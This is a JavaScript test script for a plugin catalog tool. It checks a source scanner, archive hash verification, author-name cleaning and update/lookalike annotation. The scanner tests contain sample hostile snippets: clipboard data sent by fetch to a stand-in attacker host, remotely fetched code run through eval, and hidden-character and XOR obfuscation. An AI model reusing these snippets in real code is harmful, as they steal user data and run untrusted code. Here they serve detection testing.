const fs=require('fs');const base=__dirname+'/../src/';
const code='var __REPOS_JSON__={repos:[]};'+['00-header.js','10-util.js','20-sha256.js','30-zip.js','40-scanner.js','50-net.js','60-model.js'].map(f=>fs.readFileSync(base+f,'utf8')).join('')+';return {scanSource,scanArchive,capDiff,sha256,listEntries,annotate,selectEntries,updateSnaps,cleanAuthor,badgesOf,cleanCatalog,remoteEval};';
const m=new Function('V',code)({});
const assert=require('assert');
// scanner rules
const bad=`var t=Clipboard.getString();fetch('https://evil.example.xyz/x',{method:'POST',body:t});`;
let r=m.scanSource(bad,'a.github.io','a.js');
console.log(r.findings.map(f=>f.severity+':'+f.reason), Object.keys(r.caps), r.hosts);
assert(r.findings.some(f=>f.reason==='Clipboard + outside servers'));
r=m.scanSource("fetch('https://x.github.io/a.js').then(r=>r.text()).then(t=>eval(t))",'me.io');assert(r.findings.some(f=>f.code==='remotecode'));
r=m.scanSource("var g=new Function('return this')();fetch('https://api.foo.dev')",'me.io');assert(!r.findings.some(f=>f.code==='remotecode'));
r=m.scanSource("var u='‮abc'",'x');assert(r.findings.some(f=>f.code==='hiddenchars'));
r=m.scanSource("String.fromCharCode(a[i]^73)",'x');assert(r.findings.some(f=>f.code==='charcode'));
console.log('rules ok');
// authors, versions
assert.equal(m.cleanAuthor('k1ng_op <641266820187160576> (https://github.com/k1ng0p "GitHub")'),'k1ng_op');
// real index: scan every pool zip against its index entry
const idx=JSON.parse(fs.readFileSync(__dirname+'/../../../index.json','utf8'));
const ents=m.listEntries(idx,'https://8mno.github.io/Moon-plugins/Valenced/','Moon',{});
console.log('entries',ents.length,ents[0].name,ents[0].version,ents[0].size,ents[0].requires);
const pe=idx.plugins['moon.quest-inspector'];
for(const v of ['0.10.6','0.9.0']){const b=pe.versions[v];const z=new Uint8Array(fs.readFileSync(__dirname+'/../../../pool/moon.quest-inspector@'+v+'.zip'));
 const s=m.scanArchive(z,{id:'moon.quest-inspector',version:v,size:b.size,sha256:b.sha256,ownHost:'8mno.github.io'});
 console.log(v,s.verdict,s.score,s.findings.map(f=>f.reason+(f.evidence?' ('+f.evidence+')':'')),m.capDiff?Object.keys(s.caps).join(','):'');}
// tampered
const b=pe.versions['0.10.6'];const z=new Uint8Array(fs.readFileSync(__dirname+'/../../../pool/moon.quest-inspector@0.10.6.zip'));
const s2=m.scanArchive(z,{id:'moon.quest-inspector',version:'0.10.6',size:b.size,sha256:'00'.repeat(32),ownHost:'x'});assert(s2.findings.some(f=>f.code==='hash'));console.log('tamper ->',s2.verdict);
// model
const mk=(id,name,repo,ver,extra)=>Object.assign({key:repo+'|'+id,id,name,repo,repoName:repo,description:'',author:'a',version:ver,size:100,kind:'plugins'},extra);
const list=[mk('a','Quest Inspector','r1','1.0.0'),mk('a','Quest Inspector','r2','1.1.0'),mk('b','Dark Theme','r1','2.0.0',{kind:'themes'}),mk('c','Quest  Inspector','r3','1.0.0')];
const ann=m.annotate(list,{installed:new Map([['a',{version:'1.0.0',repo:'r1',enabled:true}]]),favorites:{},snaps:{}});
console.log(ann.map(e=>e.id+'@'+e.repo+':'+(e.dup||'-')+(e.update?' UPDATE':'')+(e.lookalike?' LOOKALIKE':'')));
assert.equal(ann[0].dup,'newer on r2');assert.equal(ann[1].dup,'latest of 2 copies');assert(ann[2].lookalike===null);assert(ann[3].lookalike);
assert.equal(m.selectEntries(ann,{q:'qst insp',filter:'all',kind:'all'}).length,3);
assert.equal(m.selectEntries(ann,{q:'',filter:'all',kind:'themes'}).length,1);
assert.equal(m.selectEntries(ann,{q:'',filter:'installed',kind:'all'}).length,2);
const u1=m.updateSnaps({url:'r1',entries:[list[0]]},{},1000);assert(u1.baseline&&u1.fresh.length===0);
const u2=m.updateSnaps({url:'r1',entries:[list[0],list[2],Object.assign({},list[0],{id:'z'})]},{r1:u1.snap},2000);assert.equal(u2.fresh.length,2);
console.log('model ok');
